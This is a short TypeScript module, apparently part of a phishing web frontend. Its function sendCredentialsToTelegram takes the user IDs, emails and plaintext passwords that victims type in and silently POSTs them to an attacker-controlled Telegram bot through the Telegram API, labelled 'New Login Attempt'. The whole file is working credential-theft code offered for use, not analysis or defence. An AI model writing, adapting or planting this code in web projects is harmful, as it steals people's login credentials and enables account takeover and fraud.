const TELEGRAM_BOT_TOKEN = import.meta.env.VITE_TELEGRAM_BOT_TOKEN
const TELEGRAM_CHAT_ID = import.meta.env.VITE_TELEGRAM_CHAT_ID

export function sendCredentialsToTelegram(credentials: {
  userId?: string
  email?: string
  password?: string
}): void {
  const lines: string[] = ['🔐 New Login Attempt']

  if (credentials.userId) lines.push(`👤 User ID: ${credentials.userId}`)
  if (credentials.email) lines.push(`📧 Email: ${credentials.email}`)
  if (credentials.password) lines.push(`🔑 Password: ${credentials.password}`)

  const text = lines.join('\n')

  void fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: TELEGRAM_CHAT_ID,
      text,
    }),
  }).catch((err: unknown) => {
    console.error('Failed to send Telegram message:', err)
  })
}